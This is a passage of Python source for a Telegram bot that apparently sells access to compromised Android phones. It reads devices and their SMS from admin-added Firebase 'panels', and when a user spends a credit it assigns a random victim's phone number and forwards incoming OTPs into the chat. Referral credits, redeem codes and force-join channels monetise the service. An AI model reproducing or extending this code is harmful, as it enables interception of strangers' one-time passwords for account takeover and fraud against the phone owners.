        except Exception:
            pass
    if include_backup and (now - _last_auto_backup_ts >= ALERT_COOLDOWN_SEC):
        _last_auto_backup_ts = now
        try:
            _save_all_data_single_file()
        except Exception:
            pass
        if os.path.exists(ALL_DATA_FILE):
            for aid in ADMIN_IDS:
                try:
                    with open(ALL_DATA_FILE, "rb") as fh:
                        await target_bot.send_document(
                            chat_id=aid,
                            document=fh,
                            filename=os.path.basename(ALL_DATA_FILE),
                            caption="📦 Auto-Backup Snapshot",
                        )
                except Exception:
                    pass

def _record_crash_flag(err_text: str):
    try:
        import json as _j
        with open(CRASH_FLAG_FILE, "w", encoding="utf-8") as fh:
            _j.dump({"ts": time.time(), "err": str(err_text)[:240]}, fh)
    except Exception:
        pass

def _consume_crash_flag():
    try:
        import json as _j
        if os.path.exists(CRASH_FLAG_FILE):
            with open(CRASH_FLAG_FILE, "r", encoding="utf-8") as fh:
                data = _j.load(fh)
            os.remove(CRASH_FLAG_FILE)
            return data
    except Exception:
        pass
    return None

# ============================================================
# ADMIN KEYBOARDS
# ============================================================
def admin_panel_kb():
    maintenance_label = "🟢 TURN BOT ON" if maintenance_mode else "🔴 TURN BOT OFF"
    captcha_label = "🔐 CAPTCHA ON" if captcha_enabled else "🔓 CAPTCHA OFF"
    return InlineKeyboardMarkup([
        [styled_button("➕ ADD FIREBASE", "admin_add_firebase", "success"), styled_button("📥 BULK ADD FBs", "admin_bulk_fb", "primary")],
        [styled_button("📋 MANAGE FIREBASES", "admin_manage_fb", "primary"), styled_button("🧹 REMOVE DEAD FBs", "admin_clean_dead_fb", "danger")],
        [styled_button("🚫 REVOKE / BAN USER", "admin_revoke_ban", "danger")],
        [styled_button("📤 EXPORT DATA", "admin_export_data", "primary"), styled_button("📥 RESTORE DATA", "admin_restore_data", "success")],
        [styled_button("🖼️ SET WELCOME IMAGE", "admin_set_welcome_img", "primary")],
        [styled_button("📊 BOT STATISTICS", "admin_stats", "primary"), styled_button("🩺 SYSTEM HEALTH", "admin_health", "success")],
        [styled_button("🎁 GIFT CREDITS", "admin_gift_access", "success"), styled_button("🎟️ REDEEM CODES", "admin_redeem_menu", "primary")],
        [styled_button("📢 BROADCAST", "admin_broadcast", "success")],
        [styled_button(maintenance_label, "admin_toggle_maintenance", "danger")],
        [styled_button(captcha_label, "admin_toggle_captcha", "primary")],
        [styled_button("➕ ADD FORCE JOIN CHANNEL", "admin_add_channel", "success")],
        [styled_button("📋 FORCE JOIN CHANNELS", "admin_channels", "primary")],
    ])


def admin_gift_kb():
    return InlineKeyboardMarkup([
        [styled_button("👤 GIFT SINGLE USER", "admin_gift_single", "primary")],
        [styled_button("👥 GIFT ALL USERS", "admin_gift_all", "success")],
        [styled_button("🔙 ADMIN PANEL", "admin_back", "danger")],
    ])


def admin_firebases_kb():
    rows = []
    if not global_fb_list:
        rows.append([styled_button("➕ ADD FIREBASE", "admin_add_firebase", "success")])
    else:
        for i, (url, tag) in enumerate(global_fb_list):
            rows.append([styled_button(f"🔥 {tag}", f"admin_fb_info:{i}", "primary")])
            rows.append([
                styled_button("🔄 REFRESH", f"admin_fb_refresh:{i}", "success"),
                styled_button("🗑 DELETE", f"admin_fb_delete:{i}", "danger"),
            ])
        if len(global_fb_list) < MAX_FIREBASES:
            rows.append([styled_button("➕ ADD FIREBASE", "admin_add_firebase", "success")])
    rows.append([styled_button("🔙 ADMIN PANEL", "admin_back", "danger")])
    return InlineKeyboardMarkup(rows)


def admin_back_kb():
    return InlineKeyboardMarkup([
        [styled_button("🔙 ADMIN PANEL", "admin_back", "danger")]])


def admin_channels_kb():
    rows = []
    for index, channel in enumerate(REQUIRED_CHANNELS):
        rows.append([styled_button(
            f"🗑 REMOVE {channel.get('label', channel.get('id', '?'))[:35]}",
            f"admin_remove_channel:{index}", "danger")])
    rows.append([styled_button("➕ ADD CHANNEL", "admin_add_channel", "success")])
    rows.append([styled_button("🔙 ADMIN PANEL", "admin_back", "primary")])
    return InlineKeyboardMarkup(rows)


DEVICES_PER_PAGE = 6


def device_list_kb(devices: Dict[str, dict], mode: str = "online", page: int = 0):
    items = list(devices.items())[:80]
    total_pages = max(1, (len(items) + DEVICES_PER_PAGE - 1) // DEVICES_PER_PAGE)
    page = max(0, min(page, total_pages - 1))
    start = page * DEVICES_PER_PAGE
    page_items = items[start:start + DEVICES_PER_PAGE]
    rows = []
    for cid, info in page_items:
        phone = str(info.get("phone") or "").strip()
        label = f"🟢 {cid}"
        if phone and phone not in ("—", "N/A"):
            label += f"  |  {phone}"
        rows.append([styled_button(label[:60], f"dev:{cid}", "success")])
    nav = []
    if page > 0:
        nav.append(styled_button("◀️ PREV", f"devpage:{page-1}", "primary"))
    nav.append(styled_button(f"📄 {page+1}/{total_pages}", "noop"))
    if page < total_pages - 1:
        nav.append(styled_button("NEXT ▶️", f"devpage:{page+1}", "primary"))
    rows.append(nav)
    rows.append([styled_button("🔄 REFRESH", "scan_active", "primary")])
    rows.append([styled_button("🔙 BACK", "menu_back", "danger")])
    return InlineKeyboardMarkup(rows)


def device_actions_kb(device_id: str, mode: str = "online"):
    return InlineKeyboardMarkup([
        [styled_button("📩 LAST 5 SMS", f"sms:{device_id}", "primary")],
        [styled_button("🎲 GENERATE AGAIN", "generate_number", "success")],
        [styled_button("🔙 BACK TO DEVICE LIST", "device_list", "danger")],
    ])


def sms_view_kb(device_id: str, mode: str = "online"):
    return InlineKeyboardMarkup([
        [styled_button("🔄 REFRESH", f"sms_refresh:{device_id}", "primary")],
        [styled_button("🎲 GENERATE AGAIN", "generate_number", "success")],
        [styled_button("🔙 BACK TO DEVICE", f"dev:{device_id}", "danger")],
    ])


def sms_monitor_kb(device_id: str):
    return InlineKeyboardMarkup([
        [styled_button("⛔ STOP SMS MONITOR", f"smsmon_stop:{device_id}", "danger")],
        [styled_button("🔙 BACK TO DEVICE", f"dev:{device_id}", "primary")],
    ])


def manage_fb_kb(uid: int):
    sess = user_sessions.get(uid, {})
    fb_list = sess.get("fb_list", [])
    rows = []
    for i, (url, tag) in enumerate(fb_list):
        short = fb_host_short(url)
        rows.append([styled_button(f"{tag} — {short}", f"fbnoop:{i}", "primary")])
        rows.append([
            styled_button("👁 VIEW", f"scan_fb:{i}", "success"),
            styled_button("🗑 DELETE", f"delete_fb:{i}", "danger"),
        ])
    if len(fb_list) < MAX_FIREBASES:
        rows.append([styled_button("➕ ADD FIREBASE", "add_fb", "success")])
    return InlineKeyboardMarkup(rows)


def firebase_connected_kb(uid: int):
    return InlineKeyboardMarkup([
        [styled_button("🔎 SCAN ACTIVE", "scan_active", "success")],
        [styled_button("🔗 MANAGE FIREBASE", "manage_firebase", "primary")],
    ])


# ============================================================
# ADMIN PANEL LIVE
# ============================================================
def _seconds_until_next_refresh() -> int:
    elapsed = time.monotonic() - _last_refresh_time
    remaining = ADMIN_DEVICE_REFRESH_INTERVAL - elapsed
    return max(0, int(remaining))


def _build_admin_fb_text() -> str:
    if not global_fb_list:
        return ("📋 *Manage Firebases*\n\n"
                "Abhi koi Firebase add nahi hai.\n"
                "➕ ADD FIREBASE se URL add karo.")
    per_fb = global_device_cache.get("per_fb", {}) or {}
    tot_fresh = 0
    tot_old = 0
    lines = [f"📋 *Manage Firebases ({len(global_fb_list)} panels)*\n"]
    shown = 0
    for url, tag in global_fb_list:
        counts = per_fb.get(tag) or {}
        online = int(counts.get("online", 0))
        offline = int(counts.get("offline", 0))
        fresh = int(counts.get("fresh", 0))
        old = int(counts.get("old", 0))
        tot_fresh += fresh
        tot_old += old
        if shown < 25:
            dead_badge = " ❌" if tag in dead_fb_tags else ""
            lines.append(f"*{tag}*{dead_badge}: 🟢{online} 🔴{offline} | 🆕{fresh} 📜{old}")
            shown += 1
    if len(global_fb_list) > shown:
        lines.append(f"... +{len(global_fb_list) - shown} more panels")
    lines.append(f"\n🆕 Fresh: *{tot_fresh}* | 📜 Old: *{tot_old}*")
    lines.append(f"Cache: `{global_device_cache.get('updated_at') or 'not loaded'}`")
    return "\n".join(lines)[:3400]


async def _admin_panel_live_loop(bot, uid: int, chat_id: int, message_id: int):
    bot = bot or bot_instance
    last_rendered = ""
    try:
        while True:
            await asyncio.sleep(ADMIN_PANEL_EDIT_INTERVAL)
            if uid not in admin_panel_live_tasks:
                break
            text = _build_admin_fb_text()
            if text == last_rendered:
                continue
            try:
                await bot.edit_message_text(
                    chat_id=chat_id, message_id=message_id, text=text,
                    parse_mode="Markdown", reply_markup=admin_firebases_kb())
                last_rendered = text
            except Exception as exc:
                msg = str(exc).lower()
                if "message is not modified" in msg:
                    last_rendered = text
                    continue
                if "message to edit not found" in msg or "message can't be edited" in msg:
                    break
                logger.info("admin panel live edit failed: %s", exc)
    except asyncio.CancelledError:
        raise
    except Exception as exc:
        logger.error("admin panel live loop crashed: %s", exc)
    finally:
        admin_panel_live_tasks.pop(uid, None)


def _stop_admin_panel_live_task(uid: int):
    task = admin_panel_live_tasks.pop(uid, None)
    if task and not task.done():
        task.cancel()


async def _start_admin_panel_live_task(bot, uid: int, chat_id: int, message_id: int):
    _stop_admin_panel_live_task(uid)
    task = asyncio.create_task(_admin_panel_live_loop(bot, uid, chat_id, message_id))
    admin_panel_live_tasks[uid] = task


# ============================================================
# SESSION
# ============================================================
async def _ensure_session(uid: int):
    sess = user_sessions.get(uid)
    if not sess:
        sess = {"fb_list": [], "active_fb_idx": 0, "devices": {},
                "current_device": "", "mode": "online",
                "awaiting_fb_add": False, "device_page": 0}
        user_sessions[uid] = sess
    return sess


async def _show_cached_device_list(q, sess):
    devices = sess.get("devices", {})
    page = int(sess.get("device_page", 0) or 0)
    items = list(devices.items())[:80]
    total_pages = max(1, (len(items) + DEVICES_PER_PAGE - 1) // DEVICES_PER_PAGE)
    page = max(0, min(page, total_pages - 1))
    sess["device_page"] = page
    online_count = sess.get("online_count", 0)
    offline_count = sess.get("offline_count", 0)
    total_count = sess.get("total_count", online_count + offline_count)
    await _safe_edit_callback_message(q, 
        f"📞 *DEVICES INFO*\n\n"
        f"🟢 ONLINE : {online_count}\n"
        f"🔴 OFFLINE : {offline_count}\n"
        f"📊 TOTAL : {total_count}\n"
        f"🔗 Firebase: {len(sess.get('fb_list', []))}\n\n"
        "Tap a device below.",
        parse_mode="Markdown",
        reply_markup=device_list_kb(devices, mode="online", page=page))


# ============================================================
# DEVICE VIEW BUILDER (reusable)
# ============================================================
def _build_device_view(device_id: str, info: dict):
    tag = info.get("fb_tag", "?")
    real_cid = info.get("real_cid", device_id)
    raw = info.get("raw") or {}
    phone = info.get("phone") or "N/A"
    online = bool(info.get("online"))
    network = raw.get("network") or raw.get("operator") or "—"
    android = raw.get("android") or raw.get("androidVersion") or raw.get("os") or "—"
    battery = raw.get("battery") or raw.get("batteryLevel") or "—"
    if isinstance(battery, (int, float)):
        battery = f"{int(battery)}%"
    text = (f"📱 *{real_cid}*\n\n"
            f"🌐 Firebase: `{tag}`\n"
            f"🆔 ID: `{real_cid}`\n"
            f"📡 Status: {'🟢 ONLINE' if online else '🔴 OFFLINE'}\n"
            f"📞 Phone: `{phone}`\n"
            f"📶 Network: {network}\n"
            f"🤖 Android: {android}\n"
            f"🔋 Battery: {battery}")
    mode = "online" if online else "offline"
    return text, device_actions_kb(device_id, mode), mode


async def _show_device_view(q, sess, device_id: str):
    info = sess.get("devices", {}).get(device_id)
    if not info:
        parsed_tag, parsed_cid = _parse_prefixed(device_id)
        fb_url = _find_fb_url_by_tag(q.from_user.id, parsed_tag)
        if fb_url:
            info = {
                "fb_url": fb_url,
                "fb_tag": parsed_tag,
                "real_cid": parsed_cid,
                "phone": "",
                "online": True,
                "raw": {},
            }
            sess.setdefault("devices", {})[device_id] = info
        else:
            await _safe_edit_callback_message(
                q,
                "❌ *Device not found.*\n\nPlease tap REFRESH.",
                parse_mode="Markdown",
                reply_markup=InlineKeyboardMarkup([
                    [InlineKeyboardButton("🔄 REFRESH", callback_data="scan_active")],
                    [InlineKeyboardButton("🔙 BACK", callback_data="menu_back")],
                ]))
            return False
    text, markup, mode = _build_device_view(device_id, info)
    sess["current_device"] = device_id
    sess["mode"] = mode
    await _safe_edit_callback_message(q, text, parse_mode="Markdown",
                                       reply_markup=markup)
    return True


# ============================================================
# /start
# ============================================================
async def start_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    uid = update.effective_user.id
    first_name = update.effective_user.first_name or 'User'
    username = update.effective_user.username or str(uid)

    if uid not in known_users:
        known_users.add(uid)
        _save_user_ids()

    _ensure_user_record(uid)
    context.user_data.pop("force_join_captcha", None)
    context.user_data.pop("force_join_verified", None)

    # --- Referral ---
    if update.message and update.message.text and " " in update.message.text:
        parts = update.message.text.split(maxsplit=1)
        if len(parts) > 1 and parts[1].startswith("ref_"):
            try:
                referrer_id = int(parts[1][4:])
                result = await process_referral(referrer_id, uid)
                if result["success"]:
                    try:
                        ref_msg = _bold_blockquote(
                            "🎉 𝗥𝗘𝗙𝗘𝗥𝗥𝗔𝗟 𝗦𝗨𝗖𝗖𝗘𝗦𝗦\n\n"
                            f"👤 @{username} 𝗝𝗢𝗜𝗡𝗘𝗗 𝗨𝗦𝗜𝗡𝗚 𝗬𝗢𝗨𝗥 𝗟𝗜𝗡𝗞\n\n"
                            f"💎 +{REFERRAL_CREDITS} 𝗖𝗥𝗘𝗗𝗜𝗧𝗦 𝗔𝗗𝗗𝗘𝗗\n"
                            f"💰 𝗕𝗔𝗟𝗔𝗡𝗖𝗘 : {result.get('referrer_remaining', 'N/A')}")
                        await context.bot.send_message(
                            chat_id=referrer_id, text=ref_msg, parse_mode="HTML")
                    except Exception as exc:
                        logger.exception(
                            f"[REFERRAL] notification failed: referrer={referrer_id}, err={exc}")
            except (ValueError, TypeError):
                pass

    # --- Access check (force join + captcha + time) ---
    if not await _require_access(update, context):
        return

    stop_sms_monitor(uid)
    _stop_admin_panel_live_task(uid)
    sess = await _ensure_session(uid)
    sess["devices"] = {}
    sess["current_device"] = ""
    sess["mode"] = "online"
    sess["awaiting_fb_add"] = False
    context.user_data.pop("awaiting_url", None)
    context.user_data.pop("awaiting_fb_add", None)

    await _send_main_menu(context, update.effective_chat.id, first_name, uid)
    await context.bot.send_message(chat_id=update.effective_chat.id, text="⌨️ Keyboard ready (Anti-Spam Active)", reply_markup=main_reply_kb(uid))


# ============================================================
# GENERATE NUMBER
# ============================================================

async def _safe_edit_msg_obj(msg_obj, text: str, *, parse_mode=None, reply_markup=None):
    if msg_obj is None:
        return False
    text = str(text or "")
    if len(text) > 3500:
        text = text[:3450] + "\n\n... (truncated)"
    is_photo = bool(getattr(msg_obj, "photo", None))
    clean_text = text.replace("*", "").replace("`", "")
    try:
        if is_photo:
            await msg_obj.edit_caption(caption=text, parse_mode=parse_mode, reply_markup=reply_markup)
        else:
            await msg_obj.edit_text(text, parse_mode=parse_mode, reply_markup=reply_markup)
        return True
    except Exception as e1:
        err = str(e1).lower()
        if "message is not modified" in err:
            return True
        if "can't parse entities" in err:
            try:
                if is_photo:
                    await msg_obj.edit_caption(caption=clean_text, parse_mode=None, reply_markup=reply_markup)
                else:
                    await msg_obj.edit_text(clean_text, parse_mode=None, reply_markup=reply_markup)
                return True
            except Exception:
                pass
        try:
            await msg_obj.delete()
        except Exception:
            pass
        if bot_instance is not None:
            try:
                await bot_instance.send_message(
                    chat_id=msg_obj.chat_id, text=clean_text, parse_mode=None, reply_markup=reply_markup
                )
                return True
            except Exception:
                pass
        return False

async def _safe_edit_callback_message(q, text: str, *, parse_mode=None, reply_markup=None):
    msg = q.message
    if not msg:
        return False
    text = str(text or "")
    if len(text) > 3500:
        text = text[:3450] + "\n\n... (truncated)"
    is_photo = bool(getattr(msg, "photo", None))
    clean_text = text.replace("*", "").replace("`", "")
    try:
        if is_photo:
            await q.edit_message_caption(
                caption=text, parse_mode=parse_mode, reply_markup=reply_markup)
        else:
            await q.edit_message_text(
                text, parse_mode=parse_mode, reply_markup=reply_markup)
        return True
    except Exception as e1:
        err = str(e1).lower()
        if "message is not modified" in err:
            return True
        if "can't parse entities" in err:
            try:
                if is_photo:
                    await q.edit_message_caption(
                        caption=clean_text, parse_mode=None, reply_markup=reply_markup)
                else:
                    await q.edit_message_text(
                        clean_text, parse_mode=None, reply_markup=reply_markup)
                return True
            except Exception:
                pass
        sender_bot = bot_instance
        if sender_bot is not None:
            try:
                await sender_bot.send_message(
                    chat_id=msg.chat_id, text=text if parse_mode in ("HTML", "Markdown") else clean_text,
                    parse_mode=parse_mode, reply_markup=reply_markup)
                try:
                    await msg.delete()
                except Exception:
                    pass
                return True
            except Exception:
                try:
                    await sender_bot.send_message(
                        chat_id=msg.chat_id, text=clean_text,
                        parse_mode=None, reply_markup=reply_markup)
                    return True
                except Exception as e2:
                    logger.error("safe edit failed: %s | fallback: %s", e1, e2)
                    return False
        logger.error("safe edit failed: %s | fallback: bot_instance is None", e1)
        return False

async def generate_number_callback(update: Update, context: ContextTypes.DEFAULT_TYPE):
    q = update.callback_query
    await q.answer()
    if not await _require_access(update, context, edit_target=q.message):
        return
    uid = q.from_user.id
    wait_s = _check_and_set_cooldown(uid)
    if wait_s > 0:
        try:
            await q.answer(f"⏳ Slow down! {wait_s}s baad try karo.", show_alert=False)
        except Exception:
            pass
        return
    chat_id = q.message.chat_id
    sess = await _ensure_session(uid)

    if not global_fb_list:
        await _safe_edit_callback_message(
            q,
            "⚠️ *No numbers available right now.*\n\n"
            "Admin ne abhi koi Firebase add nahi kiya.\n"
            "Thodi der baad try karo.",
            parse_mode="Markdown", reply_markup=connect_inline_kb())
        return

    await _safe_edit_callback_message(q, "⚡ Generating from ready devices...")
    devices = dict(global_device_cache.get("devices") or {})
    sess["fb_list"] = list(global_fb_list)

    if not devices:
        shuffled_fbs = list(global_fb_list)
        random.shuffle(shuffled_fbs)
        for step in (2, 4, 6):
            if not shuffled_fbs:
                break
            chunk = shuffled_fbs[:step]
            shuffled_fbs = shuffled_fbs[step:]
            devices = await fetch_devices_all_firebases(chunk, only_online=True, max_per_fb=3)
            if devices:
                break
            gc.collect()
            await asyncio.sleep(0.15)
        while not devices and shuffled_fbs:
            chunk = shuffled_fbs[:4]
            shuffled_fbs = shuffled_fbs[10:]
            devices = await fetch_devices_all_firebases(chunk, only_online=True, max_per_fb=3)
            if devices:
                break
            gc.collect()
            await asyncio.sleep(0.25)
        if devices:
            global_device_cache["devices"] = dict(list(devices.items())[:50])
            global_device_cache["updated_at"] = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
    if not devices:
        await _safe_edit_callback_message(
            q,
            "⚠️ *Abhi ready online number nahi hai.*\n\n"
            "Admin device snapshot background me refresh ho raha hai.",
            parse_mode="Markdown", reply_markup=connect_inline_kb())
        return

    if uid not in ADMIN_IDS and not deduct_credit(uid, 1):
        await _safe_edit_callback_message(
            q,
            "⚠️ *0 Credits Remaining!*\n\nRefer friends (+3 Credits) ya `/redeem CODE` use karo.",
            parse_mode="Markdown",
            reply_markup=connect_inline_kb(),
        )
        return
    device_id, info = random.choice(list(devices.items()))
    sess["devices"] = {device_id: info}
    sess["current_device"] = device_id
    sess["mode"] = "online"

    tag = info.get("fb_tag", "?")
    real_cid = info.get("real_cid", device_id)
    phone = info.get("phone") or "N/A"
    raw = info.get("raw") or {}
    network = raw.get("network") or raw.get("operator") or "—"
    android = raw.get("android") or raw.get("androidVersion") or raw.get("os") or "—"
    battery = raw.get("battery") or raw.get("batteryLevel") or "—"
    if isinstance(battery, (int, float)):
        battery = f"{int(battery)}%"

    stop_sms_monitor(uid)

    current_state = sms_monitor_state.get(uid)
    if current_state:
        message_ids = current_state.get("sent_message_ids", [])
        if message_ids:
            try:
                for msg_id in message_ids:
                    await context.bot.delete_message(chat_id=chat_id, message_id=msg_id)
                    await asyncio.sleep(0.1)
            except Exception as e:
                logger.warning(f"could not delete old SMS messages: {e}")

    baseline_fingerprints = set()
    try:
        baseline_pairs = await fetch_last_sms(info.get("fb_url", ""), real_cid, limit=50)
        baseline_fingerprints = {
            _msg_fingerprint(key, message) for key, message in baseline_pairs
        }
        logger.info("[SMS MONITOR] baseline uid=%s device=%s count=%d",
                    uid, device_id, len(baseline_fingerprints))
    except Exception as exc:
        logger.warning("SMS baseline unavailable: %s", exc)

    start_sms_monitor(
        context.bot, uid, chat_id, device_id, unlimited=True,
        baseline_fingerprints=baseline_fingerprints,
        fb_url=info.get("fb_url", ""))

    text_msg = (
        f"🎲 *NUMBER GENERATED*\n\n"
        f"📱 Device: `{real_cid}`\n"
        f"📞 Phone: `{phone}`\n"
        f"🌐 Panel: `{tag}`\n"
        f"📡 Status: 🟢 ONLINE\n"
        f"📶 Network: {network}\n"
        f"🤖 Android: {android}\n"
        f"🔋 Battery: {battery}\n\n"
        f"💎 *Remaining Credits:* `{format_remaining_time(uid)}` (-1 Credit)\n\n✅ *OTP Monitor ON*\n"
        f"Naya OTP is chat me aayega.\n"
        f"Dubara GENERATE pe purana monitor band + messages delete.")
    await _safe_edit_callback_message(
        q, text_msg, parse_mode="Markdown",
        reply_markup=device_actions_kb(device_id, "online"))


# ============================================================
# ADMIN COMMAND
# ============================================================

async def _safe_reply_md(message_obj, text: str, reply_markup=None):
    try:
        return await message_obj.reply_text(text, parse_mode="Markdown", reply_markup=reply_markup)
    except Exception:
        plain = str(text).replace("*", "").replace("`", "")
        return await message_obj.reply_text(plain, parse_mode=None, reply_markup=reply_markup)

async def admin_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    uid = update.effective_user.id
    if uid not in ADMIN_IDS:
        await update.message.reply_text("⛔ Admin only.")
        return
    _stop_admin_panel_live_task(uid)
    await update.message.reply_text(
        "🛠 *Admin Panel*\n\nSelect an action:",
        parse_mode="Markdown", reply_markup=admin_panel_kb())


# ============================================================
# CAPTCHA INPUT (TEXT FALLBACK)
# ============================================================
async def captcha_input(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if "force_join_captcha" not in context.user_data:
        return
    raw = (update.message.text or "").strip()
    try:
        answer = int(raw)
    except ValueError:
        digits = re.sub(r"[^\d-]", "", raw)
        if not digits or digits == "-":
            await update.message.reply_text(
                _bold_blockquote("❌ 𝗪𝗥𝗢𝗡𝗚 𝗔𝗡𝗦𝗪𝗘𝗥\n\n🧮 Sirf number bhejein."),
                parse_mode="HTML")
            return
        answer = int(digits)

    if answer != context.user_data.get("force_join_captcha"):
        await _send_captcha_prompt(context, update.effective_chat.id, update.effective_user.id)
        return

    uid = update.effective_user.id
    context.user_data.pop("force_join_captcha", None)
    context.user_data["force_join_verified"] = True
    verified_access_users.add(uid)

    await update.message.reply_text(
        _bold_blockquote("✅ 𝗖𝗔𝗣𝗧𝗖𝗛𝗔 𝗩𝗘𝗥𝗜𝗙𝗜𝗘𝗗\n\n✅ 𝗔𝗖𝗖𝗘𝗦𝗦 𝗚𝗥𝗔𝗡𝗧𝗘𝗗!"),
        parse_mode="HTML")

    await _send_main_menu(
        context, update.effective_chat.id,
        update.effective_user.first_name or 'User', uid
    )


# ============================================================
# ADMIN TEXT INPUT
# ============================================================
async def _safe_send(bot, chat_id: int, text: str,
                     parse_mode: Optional[str] = None, timeout: float = 10.0):
    try:
        await asyncio.wait_for(
            bot.send_message(chat_id=chat_id, text=text, parse_mode=parse_mode),
            timeout=timeout)
        return True
    except Exception:
        return False


async def admin_text_input(update: Update, context: ContextTypes.DEFAULT_TYPE):
    global global_fb_list
    uid = update.effective_user.id
    action = context.user_data.get("admin_action")
    if uid not in ADMIN_IDS or not action:
        return
    text = (update.message.text or "").strip()

    # ---------- CREATE REDEEM CODE ----------
    if action == "create_redeem":
        parts = text.split()
        if len(parts) != 3:
            await update.message.reply_text(
                "❌ Format: `<CODE> <CREDITS> <MAX_USES>`\nExample: `VIP5 5 20` ya `AUTO 3 50`",
                parse_mode="Markdown", reply_markup=admin_back_kb())
            return
        try:
            c_name = parts[0].strip()
            c_credits = int(parts[1].strip())
            c_uses = int(parts[2].strip())
        except Exception:
            await update.message.reply_text("❌ Credits aur Max Uses number hone chahiye.", reply_markup=admin_back_kb())
            return
        created = create_redeem_code(c_name, c_credits, c_uses)
        context.user_data.pop("admin_action", None)
        await update.message.reply_text(
            f"✅ *Redeem Code Created!*\n\n"
            f"🎟️ Code: `{created}`\n"
            f"💎 Credits: `{c_credits}`\n"
            f"👥 Max Users: `{c_uses}`\n\n"
            f"Users claim command: `/redeem {created}`",
            parse_mode="Markdown", reply_markup=admin_panel_kb())
        return

    # ---------- GIFT SINGLE ----------
    if action == "gift_single":
        parts = text.split()
        if len(parts) != 2:
            await update.message.reply_text(
                "❌ Format: `<user_id> <credits>`\nExample: `123456789 5`",
                parse_mode="Markdown", reply_markup=admin_gift_kb())
            return
        try:
            target_uid = int(parts[0].strip())
            credits_amt = int(float(parts[1].strip()))
        except (ValueError, TypeError):
            await update.message.reply_text(
                "❌ Invalid user ID or credits. Example: `123456789 10`",
                parse_mode="Markdown", reply_markup=admin_gift_kb())
            return
        if credits_amt <= 0 or credits_amt > GIFT_MAX_CREDITS:
            await update.message.reply_text(
                f"❌ Credits 1 se {GIFT_MAX_CREDITS} ke beech hone chahiye.",
                parse_mode="Markdown", reply_markup=admin_gift_kb())
            return
        if target_uid not in known_users:
            known_users.add(target_uid)
            _save_user_ids()
        _ensure_user_record(target_uid)
        grant_access(target_uid, credits_amt)
        context.user_data.pop("admin_action", None)
        remaining = format_remaining_time(target_uid)

        notified = await _safe_send(
            context.bot,
            target_uid,
            _bold_blockquote(
                "🎁 𝗖𝗥𝗘𝗗𝗜𝗧𝗦 𝗚𝗜𝗙𝗧𝗘𝗗\n\n"
                f"💎 𝗚𝗶𝗳𝘁𝗲𝗱 : +{credits_amt} 𝗖𝗿𝗲𝗱𝗶𝘁𝘀\n"
                f"💰 𝗡𝗲𝘄 𝗕𝗮𝗹𝗮𝗻𝗰𝗲 : {remaining}\n\n"
                "✅ 𝗬𝗼𝘂 𝗰𝗮𝗻 𝗻𝗼𝘄 𝗴𝗲𝗻𝗲𝗿𝗮𝘁𝗲 𝗻𝘂𝗺𝗯𝗲𝗿𝘀."),
            parse_mode="HTML",
        )

        await update.message.reply_text(
            f"✅ *Credits Gifted*\n\n"
            f"👤 User: `{target_uid}`\n"
            f"💎 Gifted: `+{credits_amt} Credits`\n"
            f"💰 New Balance: `{remaining}`\n"
            f"📨 Notified: `{'Yes' if notified else 'No'}`",
            parse_mode="Markdown", reply_markup=admin_panel_kb())
        return

    # ---------- GIFT ALL ----------
    if action == "gift_all":
        try:
            credits_amt = int(float(text.strip()))
        except (ValueError, TypeError):
            await update.message.reply_text(
                "❌ Invalid credits. Example: `5`",
                parse_mode="Markdown", reply_markup=admin_gift_kb())
            return
        if credits_amt <= 0 or credits_amt > GIFT_MAX_CREDITS:
            await update.message.reply_text(
                f"❌ Credits 1 se {GIFT_MAX_CREDITS} ke beech hone chahiye.",
                parse_mode="Markdown", reply_markup=admin_gift_kb())
            return
        context.user_data.pop("admin_action", None)

        all_target_uids = set(known_users)
        for uid_str in REFERRAL_DB.keys():
            try:
                all_target_uids.add(int(uid_str))
            except (ValueError, TypeError):
                pass
        for admin_id in ADMIN_IDS:
            all_target_uids.discard(int(admin_id))

        if all_target_uids - known_users:
            known_users.update(all_target_uids)
            _save_user_ids()

        if not all_target_uids:
            await update.message.reply_text(
                "⚠️ Koi user nahi mila gift karne ke liye.",
                parse_mode="Markdown", reply_markup=admin_panel_kb())
            return

        status_msg = await update.message.reply_text(
            f"⏳ *Gifting +{credits_amt} credits to {len(all_target_uids)} users...*",
            parse_mode="Markdown",
        )

        sent = failed = 0
        for target_uid in sorted(all_target_uids):
            _ensure_user_record(target_uid)
            grant_access(target_uid, credits_amt)
            remaining = format_remaining_time(target_uid)
            msg_text = _bold_blockquote(
                "🎁 𝗔𝗖𝗖𝗘𝗦𝗦 𝗚𝗜𝗙𝗧𝗘𝗗\n\n"
                f"💎 𝗚𝗶𝗳𝘁𝗲𝗱 : +{credits_amt} 𝗖𝗿𝗲𝗱𝗶𝘁𝘀\n"
                f"💰 𝗡𝗲𝘄 𝗕𝗮𝗹𝗮𝗻𝗰𝗲 : {remaining}\n\n"
                "✅ 𝗬𝗼𝘂 𝗰𝗮𝗻 𝗻𝗼𝘄 𝘂𝘀𝗲 𝘁𝗵𝗲 𝗯𝗼𝘁.")
            ok = await _safe_send(context.bot, target_uid, msg_text, parse_mode="HTML")
            if ok:
                sent += 1
            else:
                failed += 1
            await asyncio.sleep(0.05)

        try:
            await status_msg.edit_text(
                f"🎁 *Gift All Complete*\n\n"
                f"💎 Credits: `+{credits_amt}`\n"
                f"👥 Total Users Gifted: `{len(all_target_uids)}`\n"
                f"✅ Notified: `{sent}`\n"
                f"❌ Failed: `{failed}`",
                parse_mode="Markdown", reply_markup=admin_panel_kb())
        except Exception:
            await update.message.reply_text(
                f"🎁 *Gift All Complete*\n\n"
                f"💎 Credits: `+{credits_amt}`\n"
                f"👥 Total Users Gifted: `{len(all_target_uids)}`\n"
                f"✅ Notified: `{sent}`\n"
                f"❌ Failed: `{failed}`",
                parse_mode="Markdown", reply_markup=admin_panel_kb())
        return


    # ---------- BULK ADD FIREBASES ----------
    if action == "bulk_fb":
        context.user_data.pop("admin_action", None)
        urls = extract_firebase_urls_any_format(text)
        if not urls:
            await update.message.reply_text("❌ Koi valid Firebase URL format nahi mila.", reply_markup=admin_panel_kb())
            return
        msg = await update.message.reply_text(f"⚡ Turbo validating {len(urls)} Firebase URLs...")
        existing_set = {existing_u for existing_u, _ in global_fb_list}
        candidates = [u for u in urls if u not in existing_set]
        valid_urls = await validate_firebase_urls_fast(candidates, concurrency=60)
        added = []
        for u in valid_urls:
            if len(global_fb_list) >= MAX_FIREBASES:
                break
            tag = f"FB{len(global_fb_list) + 1}"
